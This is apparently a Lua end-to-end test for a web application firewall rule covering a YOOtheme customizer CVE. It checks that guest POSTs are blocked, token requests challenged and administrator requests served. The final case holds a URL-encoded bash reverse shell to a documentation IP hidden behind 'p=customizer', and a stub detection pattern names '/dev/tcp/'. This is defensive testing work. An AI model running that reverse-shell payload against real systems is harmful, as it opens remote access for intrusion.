-- Rule 10045 (YOOtheme customizer, CVE-2026-154967) through cfm.lua: the POST
-- to `/` is refused with a length, chunked and padded; a guest's token request is challenged, an
-- administrator's preview served. A `p=customizer` in the query hides nothing.
-- The harness's decode_base64 is the identity, so the guest token is the marker.

local H = dofile("scripts/tests/cfm_lua_harness.lua")
H.real_waf()
-- 322 has no Lua: a stand-in for cfm-edge
dofile("scripts/tests/waf_engine_stub.lua").finds({ { ">& /dev/tcp/", 322, "BASH_TCP" } })
local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end
local function desc(r)
  return ("ok=%s action=%s up=%s exit=%s err=%s"):format(tostring(r.ok), tostring(r.action),
    tostring(r.upstream), tostring(r.exited), tostring(r.err))
end
local CT = "application/x-www-form-urlencoded"
local function post(uid, chunked, pad, args, cleared)
  local body = "customizer_session=" .. ("a"):rep(32) .. "_" .. uid .. "_" .. ("b"):rep(32) .. "&customizer=" .. ("A"):rep(pad)
  return H.run{ method = "POST", uri = "/", args = args or "", body = body, clearance = cleared,
    headers = { ["content-type"] = CT, ["user-agent"] = "Mozilla/5.0", host = "shop.example" },
    vars = { http_content_type = CT, http_content_length = (not chunked) and tostring(#body) or nil,
             cookie_cfm_clearance = cleared and "good" or nil, cfm_body_buffered = "1" } }  -- as `location /` sets it
end
do
for _, chunked in ipairs({ false, true }) do
  for _, pad in ipairs({ 40, 60000, 1100000 }) do
    local how = pad .. " bytes, " .. (chunked and "chunked" or "with a length")
    local r = post("0", chunked, pad)
    check(r.ok and r.exited == 403 and r.action == "block", "a guest's, " .. how .. ": blocked (" .. desc(r) .. ")")
    for _, cleared in ipairs({ false, true }) do
      r = post("0", chunked, pad, "p=customizer", cleared)
      check(r.ok and r.exited == 403, "with p=customizer in the query, " .. how .. ", cleared=" .. tostring(cleared) .. " (" .. desc(r) .. ")")
    end
    r = post("42", chunked, pad)
    check(r.ok and r.exited ~= 403 and r.action ~= "block", "an administrator's, " .. how .. ": served (" .. desc(r) .. ")")
  end
end
end
do
  local r = H.run{ method = "GET", uri = "/index.php", args = "option=com_ajax&p=customizer&format=html",
    headers = { ["user-agent"] = "Mozilla/5.0", host = "shop.example", accept = "*/*" } }
  check(r.ok and (r.action == "challenge_v2" or r.action == "challenge"), "a guest's token request: challenged (" .. desc(r) .. ")")
end
do -- a client that already solved a challenge: served, not refused (nor banned)
  local r = H.run{ method = "GET", uri = "/index.php", args = "p=customizer&product=12", clearance = true,
    headers = { ["user-agent"] = "Mozilla/5.0", host = "shop.example", accept = "text/html" },
    vars = { cookie_cfm_clearance = "good" } }
  check(r.ok and r.exited ~= 403 and r.action ~= "block", "a cleared visitor's p=customizer: served (" .. desc(r) .. ")")
end
do -- the token request hides no high-risk hit of the same request
  local r = H.run{ method = "GET", uri = "/index.php", clearance = true,
    args = "p=customizer&x=bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.0.2.4%2F44",
    headers = { ["user-agent"] = "Mozilla/5.0", host = "shop.example", accept = "text/html" },
    vars = { cookie_cfm_clearance = "good" } }
  check(r.ok and r.exited == 403, "a cleared client's reverse shell behind p=customizer: refused (" .. desc(r) .. ")")
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_cve_yootheme_customizer_e2e_test: ok")
